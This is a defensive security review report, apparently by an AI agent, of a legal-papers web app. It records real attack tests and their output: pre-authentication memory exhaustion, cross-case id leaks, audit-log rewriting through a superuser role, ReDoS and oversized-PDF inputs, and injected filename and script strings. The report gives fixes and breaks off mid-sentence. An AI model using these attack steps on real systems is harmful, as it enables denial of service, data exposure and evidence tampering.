# ALIP v3 security review

Date: 30 November 2026. A defensive review requested by the owner before first deployment.
Nothing in the project was changed; this file is the only file created. No scratch file was placed in the
repository: the attack tests lived in the operating system's temp folder and are reproduced in Appendix A.

Summary, counting what is still open at 22:29: **0 critical, 5 high, 13 medium, 14 low, 6 info**, plus two
findings fixed by someone else while the review ran (H3, L13) and one fixed in part (H4). No SQL injection, no
path traversal, no authentication bypass and no direct cross-case read of pages, files or text was found. What
was found: an anonymous user can exhaust the API's memory; the database role the application uses can silently
rewrite the audit log; two request-body ids still cross the case wall; a finished book can be changed without
reopening it; one 350-character line in a page's text stops the worker (and a 522-byte PDF makes it ask for
10.8 GB).

## Read this first: the project changed while it was being reviewed

The files were read between about 21:40 and 21:55 and the first attack runs were at about 21:52. Between 21:54
and 22:13 another process changed the project (file times, not my doing): a Claude API client was added
(`backend/app/llm.py`, `pipeline/s8b_llm.py`, `db/sql/0010_llm.sql`, new settings in `config.py`), fixes from the
other review went in (`db/sql/0011_review_fixes.sql`, `services/review.py`, `evidence.py`, `books.py`,
`core/security.py`, `pipeline/runner.py` and six pipeline stages, `deploy/alip-headers.conf`,
`deploy/alip-locations.conf`, `backend/Dockerfile`), and a deployment to a shared server was added
(`docker-compose.vps.yml`, `deploy/server.vps.conf`, `deploy/vps.py`, `deploy/vps_smoke.py`).
`docs/SECURITY.md` (last written 21:38) was not updated for any of it.

What I did about it: re-ran every attack test at 22:28 against the changed code (the output is the same as in
(a) except where noted below), re-timed the two slow patterns, and read the new files once. The new files had
one reading, not the two passes the rest had; `s8b_llm.py` was read in outline only. Line numbers in (b) are
those of the files as first read; in the seven changed service and pipeline files they may now be off by a few
lines.

| Finding | At about 21:52 | At 22:28 |
|---|---|---|
| H3 web app headers not sent | present | **fixed** (`alip-headers.conf` is included in each location). HSTS is still set only at server level: see L14 |
| H4 (1) `other_charge_sheet_id` | leak proven | **fixed**: `422 The other report does not belong to this case.` |
| H4 (2) `supplements_id` | leak proven | **still present**: `supplements_label values visible to rev1: [None, 'SECRET-REPORT-LABEL-B']` |
| H4 (3) foreign keys in `add_fact` | proven | **still present**: `rev1 writes a fir_section row with fir_id of CASE B -> 201` |
| H5 finished book can be changed | proven | **still present** (the new gate in `0011` is stricter at the moment of finishing, not after) |
| H6 slow patterns | proven | **still present**: `_ALONE` 302-char line 3.58 s, `_ROW` 306-char line 3.39 s |
| M6 model download at run time | by reading | **changed**: `backend/Dockerfile` now fetches the RapidOCR files at build time. The network is still not internal, and see M12 |
| L13 heartbeat only between stages | by reading | **fixed** (`runner.py`, a heartbeat thread). Note: a stage that is stuck in a Python loop now beats for ever and is never taken back |
| everything else in (b) | as written | re-run, **unchanged** |

New findings from the files added during the review: M12 (papers go to an outside service when the model is
switched on), M13 (self-signed certificate on a public port), M14 (the deployment script), L14, L15.

---

## (a) Scope and method

Read in full: `docs/SECURITY.md`, `CLAUDE.md`, `backend/app/main.py`, `api/deps.py`, `api/routes_*.py`,
`core/security.py`, `core/storage.py`, `core/audit.py`, `config.py`, `db/session.py`, `db/sqlfiles.py`,
`db/sql/0003_platform.sql`, `0004_bundle.sql`, `services/*.py`, `pipeline/runner.py`, `s1_ingest.py`, `s2_ocr.py`,
`s6_duplicates.py`, `ocr/engines.py`, `ocr/align.py`, `rag/retrieval.py`, `rag/embeddings.py`, `cli.py`, `worker.py`,
`logging_setup.py`, `scripts/devserver.py`, both Dockerfiles, `pyproject.toml`, `requirements.lock`, both compose
files, `deploy/*`, `.env.example`, `.gitignore`, `.github/workflows/ci.yml`, `tests/conftest.py`,
`tests/test_api_security.py`. Read in part (search and the relevant lines): `0001_core.sql`, `0005`, `0006`,
`s8_extract.py`, `common.py`, every regular expression in `domain/`, `pipeline/`, `rag/`.

Attacks were attempted for real against the application built by `create_app()` on the embedded PostgreSQL 16
(a fresh full-schema database per test, `ALIP_TEST_PGDIR` pointed at a private temp folder). Docker, nginx and
the backup scripts could not be run on this machine: every statement about them is from reading the files and
is marked "by reading".

### Commands run and their real output

1. The project's own security tests:

```
backend> ALIP_TEST_PGDIR=<temp>\alip_secreview_pg  .venv\Scripts\python.exe -m pytest tests/test_api_security.py
............                                                             [100%]
12 passed, 1 warning in 27.91s
```

2. Attack attempts, first batch (`secreview_attacks.py`, Appendix A). 18 passed, 2 failed. Both failures were
   mistakes in my own test, not defences, and both were re-run correctly in the second batch:

```
backend> .venv\Scripts\python.exe -m pytest -p tests.conftest <temp>\secreview_attacks.py -s -q --rootdir . -c pyproject.toml
[body-before-auth] anon bad JSON -> 422 | anon multipart wrong field -> 401 | anon multipart right field -> 401
[anon 40 MB JSON to /auth/login] status 422 in 0.20s, python peak alloc 189 MB
[lockout] right password after 5 anonymous failures -> 401 {'detail': 'This account is locked for a while after too many wrong attempts.'}
[enumeration] wrong pw on locked REAL account -> {'detail': 'This account is locked for a while after too many wrong attempts.'} | unknown account -> {'detail': 'Wrong user name or password.'}
[IDOR status] rev1 sets MISFILED pointing at case B's report -> 200 {"id":1,"charge_sheet_id":1,"code":"M05","status":"MISFILED","other_charge_sheet_id":2,...
[IDOR status] other_label values now visible to rev1: ['SECRET-REPORT-LABEL-B']
[IDOR supplements_id] -> 201 {"id":3,"fir_id":1,"label":"mine-2",...,"supplements_id":2,...
[IDOR supplements_id] supplements_label values visible to rev1: [None, 'SECRET-REPORT-LABEL-B']
[IDOR fact] fir_section fields: [('fir_id', False), ('act', False), ('section', False), ('section_as_written', False)]
[IDOR fact] rev1 writes a fir_section row with fir_id of CASE B -> 201 {"id":1,"case_id":1,"charge_sheet_id":1,"fir_id":2,...
[IDOR fact] same with a fir_id that does not exist -> 409 {"detail":"insert or update on table \"fir_section\" violates foreign key constraint \"fir_section_fir_id_fkey\"","rule":"fir_section_fir_id_fkey"}
[control] rev1 against case B: {'/cases/2': 404, '/books/2': 404, '/books/2/file': 404, '/books/2/spans': 404, '/cases/2/facts/statement': 404, '/cases/2/export/not-supplied.pdf': 404, '/cases/2/search?q=page': 404, 'PUT status': 404, 'POST span': 404, 'supp upload for B report': 422}
[audit] app role / superuser / table owner: ('postgres', True, 'postgres')
[audit] after rewrite, /admin/audit/verify says: {'rows': 3, 'intact': True, 'broken': []} | case.create now attributed to: rev2
[audit tz] server TimeZone=Asia/Calcutta: broken=0; same rows, session TimeZone changed: broken=2 of 2
[db integrity] update text: refused: (psycopg.errors.RestrictViolation) page_ocr 1: an OCR reading is never
[db integrity] update words_json/confidence: ALLOWED (1 row)
[db integrity] delete + insert reading: ALLOWED
[db integrity] book.received_on: ALLOWED
[db integrity] book.size_bytes: ALLOWED
[db integrity] book.uploaded_by: ALLOWED
[db integrity] book.uploaded_at: ALLOWED
[db integrity] book.sha256: refused: (psycopg.errors.RestrictViolation) book 1: sha256, page_count, case, k
[db integrity] span confirmed_by 'System:rule' (capital S): ALLOWED
[db integrity] span confirmed_by 'pipeline' (no such user): ALLOWED
[finish gate] span: 201 | finish -> 200 {"id":1,"case_id":1,"kind":"chargesheet",...
[finish gate] reject the only span AFTER finish -> 200 | book state: finished | coverage: {... 'pages_covered': 0, ... 'state': 'finished', ... 'balanced': False, 'not_finished_because': ['1 pages are in no span', '1 pages have no span confirmed by a person']}
[job] run: [(1, 'queued')]
[job] last_error shown to reader: FileDataError: Failed to open file 'C:\\Users\\...\\data\\originals\\1\\d3e0d04e...
[job] traceback tail shown to reader: v\Lib\site-packages\pymupdf\__init__.py", line 3038, in __init__ |     raise FileDataError(...) | pymupdf.FileDataError: Failed to open file 'C:\\Users\\...\\originals\\1\\d3e0d04e....pdf' as type pdf. |
[export] case with U+0001 in label -> 201
[export] docx -> 500 {"detail":"The server could not complete the request.","request_id":"19c2510c6fbb426a"} | pdf -> 200
[export pdf] disposition: attachment; filename="not-supplied-case-1.pdf" | markup shown literally: True | images: 0
[must_change] before change: {'/cases': 403, '/segment-codes': 403, '/law/sections': 403, '/facts/tables': 403, '/auth/me': 200, 'POST /cases': 403} | 'change' to the SAME password -> 200 {"status":"password changed; sign in again"}
[must_change] after that, GET /cases -> 200 | must_change flag: False
[cookie] set-cookie (env=test, cookie_secure default): ['alip_session=...; HttpOnly; Max-Age=43200; Path=/; SameSite=strict', 'alip_csrf=...; Max-Age=43200; Path=/; SameSite=strict']
[session] second login: token rotated: True | live sessions for one user now: 2 200
[reader] 5 plain GETs by a reader wrote 5 audit rows (ip recorded: None); audit rows without ip overall: 6
[audit actor] rows written by anonymous requests: ['admin1|auth.login|app_user|1', '<script>alert(1)</script>'] | NUL-byte username -> 500 {"detail":"The server could not complete the request.","request_id":"9ee7d0548a1c436b"}
[upload] 522 byte PDF with one 14400x14400 pt page -> 201 | at 300 DPI the worker asks for 60000x60000 px RGB = 10.8 GB (plus PNG encode)
[upload] embedded file accepted -> 201 | stored name: 'passwd%0D%0AX-Injected 1.pdf' | storage_path: 1/2dd26324...6019.pdf
[download] headers: {'content-type': 'application/pdf', 'content-disposition': 'attachment; filename="book-1.pdf"', 'x-content-type-options': 'nosniff', 'content-security-policy': "default-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'", 'cache-control': 'no-store'}
FAILED ::test_body_is_parsed_before_auth - assert (422 == 422 and 401 == 422)      <- my assertion was wrong: see batch 2
FAILED ::test_db_error_text_reaches_the_client - KeyError: 'id'                    <- my fixture was wrong: see batch 2
```

3. Second batch (`secreview_attacks2.py`, Appendix A). 6 passed:

```
[multipart before auth] anonymous upload answered 401; bytes the server parsed and spooled first: 20,971,520
[multipart] spool threshold / limits: 1048576 1048576
[docs] env != prod: GET /api/v1/docs -> 200 | /api/v1/openapi.json -> 200 (56593 bytes, 63 paths)
[docs] CSP on the docs page: None
[cors] evil origin preflight -> 400 None | configured origin -> 200 http://localhost:5173 true
[xff] trusted hops -> (one value, two values, none): {'0': ('172.18.0.5', '172.18.0.5', '172.18.0.5'), '1': ('6.6.6.6', '6.6.6.6', '172.18.0.5'), '2': ('172.18.0.5', '9.9.9.9', '172.18.0.5')}
[rate] 11 anonymous failures: [401, 401, 401, 401, 401, 401, 401, 401, 401, 401, 429] | a different client with the right password then gets: 429 {"detail":"Too many sign-in attempts. Wait a minute."}
[errors] span -> 201 ...
[errors] M01 span without a report -> 409 {"detail":"new row for relation \"segment_span\" violates check constraint \"m_needs_report\"","rule":"m_needs_report"}
[errors] bad value type -> 409 {"detail":"invalid input syntax for type integer: \"abc\"","rule":null}
[errors] bad report_type -> 409 {"detail":"new row for relation \"charge_sheet\" violates check constraint \"charge_sheet_report_type_check\"","rule":"charge_sheet_report_type_check"}
[errors] NUL byte in label -> 500 {"detail":"The server could not complete the request.","request_id":"5e53ed061e584087"}
[errors] unknown status -> 404 {"detail":"Not found."}
[password] argon2 parameters: {'time_cost': 3, 'memory_cost': 65536, 'parallelism': 4, 'hash_len': 32, 'salt_len': 16} Type.ID
[password] 'password1234': problems = []
[password] 'Qwerty123456': problems = []
[password] 'aaaaaabbbbbb': problems = ['too repetitive']
[password] 'abcdef123456': problems = []
```

4. Timing of two loops that run on page text (inline `python -c`, code in Appendix A):

```
2000 words on one line each side: 0.81 s, disagreements 4000
4000 words on one line each side: 3.19 s, disagreements 8000
8000 words on one line each side: 19.46 s, disagreements 16000
read_printed_number, line of 5000 dashes + x: 0.86 s
read_printed_number, line of 10000 dashes + x: 3.47 s
read_printed_number, line of 20000 dashes + x: 12.96 s
```

5. Regular expressions that run on page text. A sweep over every compiled pattern with a grid of inputs did
   not finish: two runs were killed by their time limits (540 s and 280 s), and a third (170 s) stopped inside
   the grid after its first result. So the sweep is **incomplete**: the patterns in `s5_boundaries.py`,
   `s8_extract.py`, `s9_seizure.py` and `rag/chunking.py` were not timed. What the runs did print:

```
SLOW identifiers._PATTERNS[cheque]              2000 chars 0.032s, x4.0 per doubling (~n^2.0) -> 100k-char line ~77s  input 'cheque no '+'\t'*n+''
SLOW identifiers._PATTERNS[serial]              2000 chars 0.017s, x4.1 per doubling (~n^2.0) -> 100k-char line ~49s  input 'sr no '+' '*n+''
SLOW s1_ingest._ALONE                            240 chars:   1.50s  order ~n^3.9  ...   input ''+'\t'*n+'!'
```

   The two patterns the sweep hung on, each timed alone in its own process on a line that survives
   `lines_of()` unchanged (`redos_one.py`, Appendix A):

```
s1_ingest._ALONE   '-' + tab*n + 'x'          n=50     line length 52        0.004 s
s1_ingest._ALONE   '-' + tab*n + 'x'          n=100    line length 102       0.054 s
s1_ingest._ALONE   '-' + tab*n + 'x'          n=200    line length 202       0.731 s
s1_ingest._ALONE   '-' + tab*n + 'x'          n=400    line length 402      10.920 s
s1_ingest._ALONE   '-' + tab*n + 'x' n=800  > 20 s (killed)
s1_ingest._ALONE   '- ' * n + 'x'             n=800    line length 1601      0.000 s
s1_ingest._AT_EDGE 'a' + ('  b')*n            n=800    line length 2401      0.000 s
s4_index._ROW      '1 ' + 'a '*n              n=800    line length 1603      0.000 s
s4_index._ROW      '1 a' + ' '*n + 'x'        n=50     line length 56        0.004 s
s4_index._ROW      '1 a' + ' '*n + 'x'        n=100    line length 106       0.048 s
s4_index._ROW      '1 a' + ' '*n + 'x'        n=200    line length 206       0.688 s
s4_index._ROW      '1 a' + ' '*n + 'x'        n=400    line length 406      10.597 s
s4_index._ROW      '1 a' + ' '*n + 'x' n=800  > 20 s (killed)
s4_index._ROW      '1 a' + '. '*n + 'x'       n=800    line length 1606      0.027 s
```

   End to end, from a real PDF text layer through `read_pdftext` and `read_printed_number` (the OCR readers
   join words with single spaces, so the run of spaces has to sit inside one word: an em space, U+2003, does):

```
tab       n=300: _ALONE.match   3.54 s | read_printed_number on a 3-line page   7.06 s | lines kept: 3
em space  n=300: _ALONE.match   4.51 s | read_printed_number on a 3-line page   8.97 s | lines kept: 3
space     n=300: _ALONE.match   3.58 s | read_printed_number on a 3-line page   7.08 s | lines kept: 3
one-page PDF, text-layer line = "(" + 150 em spaces + "x" (line length 152, first char '('): read_printed_number took 0.62 s
one-page PDF, text-layer line = "(" + 250 em spaces + "x" (line length 252, first char '('): read_printed_number took 4.41 s
one-page PDF, text-layer line = "(" + 350 em spaces + "x" (line length 352, first char '('): read_printed_number took 16.41 s
```

6. Searches: network clients and telemetry in `backend/app` (`requests|httpx|urllib|http.client|aiohttp|
   anthropic|openai|boto3|huggingface_hub|sentry|subprocess|urlopen|download|from_pretrained`): **no hit** except
   `import socket` in `pipeline/runner.py:24` (used for `gethostname()` only). String-built SQL
   (`f"""`, `f"SELECT…`, `.format(`, `exec_driver_sql`, `run_script`, `text(f`): 22 places, each read; see I1.

---

## (b) Findings

Severity is for this deployment: privileged papers, a small office, one internet-facing VPS.

### HIGH

**H1. Anyone on the internet can exhaust the API's memory: bodies are read before authentication, up to 705 MB each.**
- Where: `backend/app/main.py:82-84` (the only size check: `Content-Length` above 705 MB, for every route, and
  only when the header is present); FastAPI reads the body before it runs `current_user`; `docker-compose.yml:21`
  (`tmpfs: [/tmp]`) and `:54` (`mem_limit: 2g`); `deploy/alip-locations.conf:4` (`client_max_body_size 705m` for
  all of `/api/`, including `/api/v1/auth/login`); `deploy/alip-proxy.conf:8` (`proxy_request_buffering off`).
- Attack: no account needed. (1) POST a 700 MB JSON body to `/api/v1/auth/login` (or any JSON route): it is
  buffered in RAM and parsed. (2) POST a 700 MB multipart body to `/api/v1/cases/1/books`: the file is spooled to
  `/tmp`, which in the container is a tmpfs, that is, RAM charged to the API's 2 GB limit. Three parallel
  requests kill the API container; repeat every few seconds. nginx allows 30 connections and 20 requests per
  second per address, so one address is enough.
- Proof: `anon bad JSON -> 422` (parsed before the 401); `anon 40 MB JSON to /auth/login: status 422, python peak
  alloc 189 MB` (4.7 times the body); `anonymous upload answered 401; bytes the server parsed and spooled first:
  20,971,520`. The claim in SECURITY.md "size limited while streaming" is true only for the copy made in
  `storage.receive_pdf`, which happens after the whole body has already been stored.
- Also a plain reliability bug: two signed-in users uploading 700 MB files at the same time put 1.4 GB into a
  2 GB container.
- Fix: (a) in nginx, `client_max_body_size 64k` for `/api/` and 705m only for the two upload locations;
  (b) in the app, a pure ASGI middleware that rejects by path: a small cap for everything except the upload
  routes, counting bytes actually received (works without `Content-Length`), and for upload routes a session
  check in the database before the body is read; (c) `TMPDIR=/data/tmp` (disk, not RAM) for the API, or a tmpfs
  with an explicit `size=` and a memory limit to match.

**H2. The application's database role is the owner and a superuser: the "append-only" audit log and every
"immutable" trigger can be switched off, and the hash chain recomputed so the check still says "intact".**
- Where: `docker-compose.yml:11` and `:31` (the API, the worker and the migrations all connect as `alip`, which
  is `POSTGRES_USER`, the cluster superuser and owner of every table); `db/sql/0003_platform.sql:61-91` (the
  chain is an unkeyed SHA-256 of the row's own columns; nothing is stored outside the database);
  `api/routes_admin.py:126` (docstring "there is no route, and no database permission, to change it": false).
- Attack: anyone who gets SQL as the application (a future injection bug, a stolen `.env`, a compromised
  dependency): `ALTER TABLE alip.audit_log DISABLE TRIGGER audit_log_no_change`, edit or delete rows, recompute
  `prev_hash`/`row_hash` with the formula the view uses, re-enable. The same works for
  `book_identity_immutable_trg`, `page_ocr_text_immutable_trg`, `book_finish_gate_trg`. A superuser can also run
  `COPY ... TO PROGRAM` (commands inside the database container). Removing the newest rows cannot be detected at
  all, because nothing records the head of the chain anywhere else.
- Proof: `after rewrite, /admin/audit/verify says: {'rows': 3, 'intact': True, 'broken': []} | case.create now
  attributed to: rev2`. In the test the role is `postgres`, in compose it is `alip`: both owner and superuser.
- SECURITY.md does not admit this. It puts "root on the server" and "a malicious administrator" out of scope;
  the exposure here is the ordinary application credential.
- Fix: three roles. `alip_owner` (migrations only, owns the schema); `alip_app` (API and worker: `NOSUPERUSER`,
  not owner, `SELECT, INSERT` on `audit_log` and nothing else on it, ordinary DML elsewhere); the bootstrap
  superuser, used by nobody. Then anchor the chain: once a day write the newest `(id, row_hash)` somewhere the
  server cannot rewrite (the off-site backup manifest, an email to the advocate). Optionally make the hash an
  HMAC with a key that is not in the database.

**H3. [FIXED during the review, 22:07; kept for the record] The web app's Content-Security-Policy, X-Frame-Options, nosniff and HSTS headers are not sent with the
page (nginx `add_header` inheritance).** By reading; nginx could not be run here.
- Where: `deploy/alip-locations.conf:8-13` set the headers at server level; `:28` (`location /assets/`) and `:29`
  (`location /`) each have their own `add_header Cache-Control ...`. In nginx a block with any `add_header` of
  its own inherits none from the level above. The HSTS line in `deploy/server.prod.conf:23` is lost the same way.
- Result: `index.html` and every script are served with `Cache-Control` only. No CSP (no second line of defence
  if paper text ever reaches the DOM as markup), no `frame-ancestors` / `X-Frame-Options` (the sign-in page can
  be framed), no HSTS on the first response. API responses are not affected: the application sets its own
  headers (`main.py:91-104`).
- The SECURITY.md row "the web app's CSP allows scripts and styles from its own origin only" is not in effect.
- Fix: put the security headers (and HSTS in the production file) in one file and `include` it inside every
  `location` that has an `add_header`. Check on the server: `curl -sI https://host/ | grep -i content-security`.

**H4. [1 of 3 fixed during the review; 2 and 3 still open] Three ids taken from a request body are not checked against the case: a reviewer of case A can link to,
and read the label of, any report of any other case, and can attach rows to another case's records.**
- Where and proof:
  1. `services/review.py:213-239` (`set_status`; route `PUT /reports/{id}/status/{code}`,
     `routes_review.py:181-184`): `other_charge_sheet_id` is written unchecked; the status board
     (`routes_review.py:166-172`) then returns `o.label AS other_label`. Proof: `other_label values now visible
     to rev1: ['SECRET-REPORT-LABEL-B']`.
  2. `services/review.py:182-203` (`add_report`): `supplements_id` unchecked; `routes_cases.py:72-74` returns
     `sup.label AS supplements_label`. Proof: `supplements_label values visible to rev1: [None,
     'SECRET-REPORT-LABEL-B']`.
  3. `services/evidence.py:134-148` (`add_fact`): `values` may set any non-proof column, which includes the
     foreign keys `fir_id`, `person_id`, `accused_person_id`, `maker_person_id`, `statement_id`,
     `expert_report_id`, `seizure_id`, `panchnama_id`, `seized_item_id`, `parade_id`, `order_event_id`
     (`0005_extraction.sql`). Proof: `rev1 writes a fir_section row with fir_id of CASE B -> 201`; a missing id
     answers 409 with the constraint name, so the ids of other cases can be probed.
- Impact, stated exactly: by counting ids upward a reviewer reads the label of every report in the system,
  learns which FIR, person and statement ids exist, and can plant references to another client's records. Page
  text, files and extracted values of the other case are **not** readable this way (control test: every direct
  route answered 404).
- SECURITY.md: "every id in a URL is resolved to its case and checked". True for URLs; false for bodies.
- Fix: in `set_status` and `add_report` run the check `_check_span_fields` already uses for `charge_sheet_id`,
  and refuse a report that supplements itself. In `add_fact` either remove every `*_id` column from what a
  client may set, or check each against its parent's case. Best: composite foreign keys `(id, case_id)`, so the
  database refuses a cross-case reference whatever the code does.

**H5. A finished book can be changed without reopening it; the finish gate is checked once and never again.**
- Where: `db/sql/0004_bundle.sql:227-248` (the gate fires only on `UPDATE book`); `services/review.py:70-136`
  (create, correct, unconfirm, reject span: no look at `book.state`); `routes_cases.py:173` (reopen is
  administrator-only, so finished is meant to be final).
- Proof: `finish -> 200`, then `reject the only span AFTER finish -> 200 | book state: finished | pages_covered: 0
  ... not_finished_because: ['1 pages are in no span', ...]`. Any reviewer can do it. It is in the audit log, but
  the book keeps saying "finished", with `finished_by` naming the person who finished it properly.
- Why high: the output goes into court applications and "finished" is the sign that the breakdown is complete.
- Fix: a trigger on `segment_span`, `segment_status` and `charge_sheet_extent` that raises while the book is
  `finished`; or the services refuse with "reopen the book first".

**H6. One line of about 350 characters in a page's text stops the worker; a longer one stops it for days.**
- Where: `pipeline/s1_ingest.py:64` (`_ALONE`: four runs in a row that can each take the same white space, so
  the time grows with the fourth power of the line length) and `pipeline/s4_index.py:24` (`_ROW`: the same
  shape, `\s*[.\s·…_-]*\s+` after a lazy `.{3,}?`).
- Proof ((a) item 5): a 402-character line costs 10.9 s in `_ALONE` and 10.6 s in `_ROW`; each doubling costs
  about 15 times more. From an actual PDF: `text-layer line = "(" + 350 em spaces + "x": read_printed_number took
  16.41 s`. By the measured growth a 1 000-character line is about 18 minutes and a 3 000-character line about a
  day, for one line of one page. A plain run of dashes is quadratic instead: `line of 20000 dashes + x: 12.96 s`.
- Who: any reviewer, or whoever produced a PDF that a reviewer uploads in good faith (the other side's papers).
  It needs no skill beyond a text layer with a wide gap in the top three or bottom two lines of a page, so an
  ordinary born-digital document could do it by accident.
- What happens: the stage never returns. It runs in one transaction with no time limit, and the heartbeat is
  written only between stages (`runner.py:136-140`). There is one worker and the queue is first in, first out,
  so every other book of every case waits until someone restarts the container. After the restart the same job
  is taken back (10 minutes later) and hangs again, up to 3 attempts.
- Related loops with the same effect, weaker: `pipeline/ocr/align.py:76-90` compares all words that sit on one
  text line pairwise (proof: `8000 words on one line each side: 19.46 s`, and 16 000 disagreement rows: every
  digit disagreement becomes an issue, so one page can also flood the issue queue);
  `pipeline/s6_duplicates.py:65-72` compares every page with every earlier page of the case (6000 pages of
  similar length = up to 18 million `fuzz.ratio` calls; by reading); `domain/identifiers.py:57,60` (cheque and
  serial patterns) are quadratic in a run of white space after the keyword.
- Fix: before any pattern runs, collapse every run of white space (all Unicode spaces) to one space and cap the
  line at a few hundred characters; rewrite `_ALONE` and `_ROW` so that no two neighbouring runs can match the
  same character; cap words per page in the comparison; give each stage a wall-clock budget and a heartbeat
  thread; fail the page with an issue, not the worker. Then finish the sweep this review could not complete.

### MEDIUM

**M1. A 522-byte PDF makes the worker ask for 10.8 GB.** `core/storage.py:71-82` checks magic bytes, encryption
and page count, never page size; `pipeline/s1_ingest.py:43` renders every page at 300 DPI with no pixel limit.
Proof: `522 byte PDF with one 14400x14400 pt page -> 201 | at 300 DPI ... 60000x60000 px RGB = 10.8 GB` (computed,
not executed). The worker (limit 8 GB) is killed; the job is taken back after 10 minutes and tried 3 times, so
one upload stops all processing for about half an hour. A page larger than roughly A0 that does fit in memory
then fails in Pillow's decompression-bomb guard, which is not caught as `EngineUnavailable`, so that book can
never be processed. Fix: before rendering, compute the pixel count from `page.rect` and the DPI; above a limit
(say 60 million pixels) render at a lower DPI and raise an issue.

**M2.** (Number not used: the slow-pattern finding was raised to H6 after it was measured.)

**M3. Anyone can lock any account, including the only administrator, again and again; and the lock message
reveals which user names exist.** `core/security.py:89-91` and `:93-97`. Five wrong passwords lock the account for
15 minutes from any address; repeat every 15 minutes. The locked answer differs from the unknown-user answer.
Proof: `right password after 5 anonymous failures -> 401 ... locked` and `wrong pw on locked REAL account ->
'...locked...' | unknown account -> 'Wrong user name or password.'`. SECURITY.md says "the same answer for a wrong
name and a wrong password": not after five tries. Also `:93-96` reads the counter and writes it back (not
atomic), so parallel guesses each count as one. Fix: the same generic message for a locked account; slow down
per (account, address) instead of a hard lock, or keep the lock and add the second factor SECURITY.md already
suggests; `UPDATE ... SET failed_logins = failed_logins + 1 RETURNING`.

**M4. The audit chain check depends on the session time zone, and its fields are joined by a character the data
can contain.** `0003_platform.sql:69` and `:89` hash `at::text`, which PostgreSQL writes in the session's
`TimeZone`. Proof: `server TimeZone=Asia/Calcutta: broken=0; same rows, session TimeZone changed: broken=2 of 2`.
A changed server or container time zone, a restore on another machine, or a client with `PGTZ` set reports every
row broken; on that day nobody can tell a real break from a false one. Fields are joined with `|` unescaped,
and `actor` is free text chosen by an anonymous caller on a failed sign-in (`routes_auth.py:55`; proof: actor
`'admin1|auth.login|app_user|1'` was stored). `actor_role`, `ip` and `request_id` are not in the hash. Fix: hash
`to_char(at AT TIME ZONE 'UTC', ...)` and a JSON encoding of all columns; record failed sign-ins with a fixed
actor such as `anonymous` and the typed name in `after`.

**M5. "Cannot be changed" covers fewer columns than claimed, and "confirmed by a person" is a case-sensitive
prefix test.** Proof (as the application role, triggers left on): `update words_json/confidence: ALLOWED`,
`delete + insert reading: ALLOWED` (`0004_bundle.sql:62-69` blocks only UPDATE of text, engine, page),
`book.received_on / uploaded_by / uploaded_at / size_bytes: ALLOWED` (`0004_bundle.sql:25-35`; `received_on` is
the date an argument about late supply rests on), `span confirmed_by 'System:rule': ALLOWED`, `'pipeline':
ALLOWED` (`0004_bundle.sql:197-199`; `0005` uses `!~ '^(system|rule|ml|llm):'`). `charge_sheet_extent` refuses
only `system:` and `rule:` (`0004:135`); `segment_status.confirmed_by`, `charge_sheet.confirmed_by`,
`issue.resolved_by`, `ocr_disagreement.resolved_by`, `book.finished_by` have no check. Through the API these
fields are always the session user, and user names cannot contain `:` (`security.py:35`, `0003:8`), so no API
user can pose as a machine or as another person: the gap is at database level (the worker, a script, a bug).
The boolean in `book_identity_immutable` (`0004:27-29`) was read for precedence: it is `A OR B OR ... OR (C AND
D)`, which is what was meant, and the compared columns are all `NOT NULL`. OK.
Fix: add the other book columns to the trigger; `BEFORE DELETE` triggers on `book`, `page`, `page_ocr`; include
`words_json`; replace the prefix tests by a reference to `app_user.username`.

**M6. Outbound calls: the "None" in SECURITY.md is not what the default build does.** By reading; RapidOCR is not
installed on this machine, so its download was not observed.
- No HTTP client is imported anywhere in `backend/app` (search in (a) item 6). Good.
- `backend/Dockerfile:22-24` installs `rapidocr` by default, `config.py:42` makes `paddle` the default second
  engine, and `engines.py:151` builds `rapidocr.RapidOCR()` with default arguments, which fetches model files on
  first use unless they are already present. SECURITY.md says so itself, a few lines after "None". Nothing puts
  the weights into the image.
- `docker-compose.yml:92-93`: the network named `internal` is an ordinary bridge (no `internal: true`): the API,
  the worker and the database can all open connections to the internet. Nothing enforces "no outbound".
- With `read_only: true` and a package directory owned by root the download cannot be saved; that error is not
  `EngineUnavailable`, so the OCR stage fails (`s2_ocr.py:45-49`).
- Fix: fetch the model files at build time with pinned SHA-256 and pass their paths explicitly; put `api`,
  `worker` and `db` on a network with `internal: true` and only `web` on a second, outward one.

**M7. Privileged text can reach the logs and the Jobs screen through error messages.**
- `db/session.py:29`: the engine is created without `hide_parameters=True`; `main.py:134` and `:139` log
  unexpected errors with the exception. A SQLAlchemy error prints the statement and its bound parameters (page
  text, search text, typed values). SECURITY.md: "logs hold ... never page text": not guaranteed.
- `pipeline/runner.py:163-169` stores `str(exc)` and 3 000 characters of traceback; `routes_cases.py:133` and
  `:235-240` return them to every reader of the case. Proof: `traceback tail shown to reader:
  ...site-packages\pymupdf\__init__.py", line 3038 ... Failed to open file 'C:\\Users\\...\\originals\\1\\d3e0...pdf'`.
- `deploy/nginx.conf:30`: the error log at `warn` writes the full request line, query string included, for every
  rate-limited request; the access log format was written to avoid exactly that. By reading.
- Fix: `hide_parameters=True`; keep tracebacks in the server log and show the user a short message with the job
  id; raise the error-log threshold or accept and document it.

**M8. Backups: the passphrase has to sit on the server, the cipher is not authenticated, and a failed `tar` still
prints "done".** By reading `deploy/backup.sh`; never run.
- `:15-16`, `:40`: symmetric `openssl enc` needs the passphrase file on the server for every run, so whoever
  takes the server takes the backups. SECURITY.md: "a passphrase kept off the server": not possible this way.
- `:40`: AES-256-CBC has no integrity protection; the `.sha256` beside the file is not a secret.
- `:13`, `:39-40`: `set -e` without `pipefail`: if `tar` fails, the pipeline's status is that of `openssl`. The
  dump and the file copy are taken at different moments with the stack running.
- `:20-29`: a full plaintext copy of the database and of every paper is written under `/tmp` first; `kill -9` or
  a power cut leaves it there.
- Fix: public-key encryption (`age -r <public key>` or `gpg --encrypt`): the server holds only the public key,
  and the format is authenticated. Stream `pg_dump` and `tar` into it without temp files; check each command's
  status; run the restore test on another machine.

**M9. Started without the production overlay, the stack runs in development mode and says nothing.**
`config.py:20` (`env` defaults to `dev`), `:26`, `:34`, `.env.example:8-10`; `docker-compose.yml` does not set
`ALIP_ENV`. `make up` plus any TLS proxy in front gives: API docs and the whole OpenAPI description to anonymous
callers (proof: `GET /api/v1/docs -> 200 | openapi.json -> 200 (63 paths)`), a session cookie without `Secure`,
no HSTS, no check of origins or of the database password. With `ALIP_TRUSTED_PROXY_COUNT=0` (the code default)
behind nginx all users share nginx's address (proof: `11 anonymous failures ... a different client with the
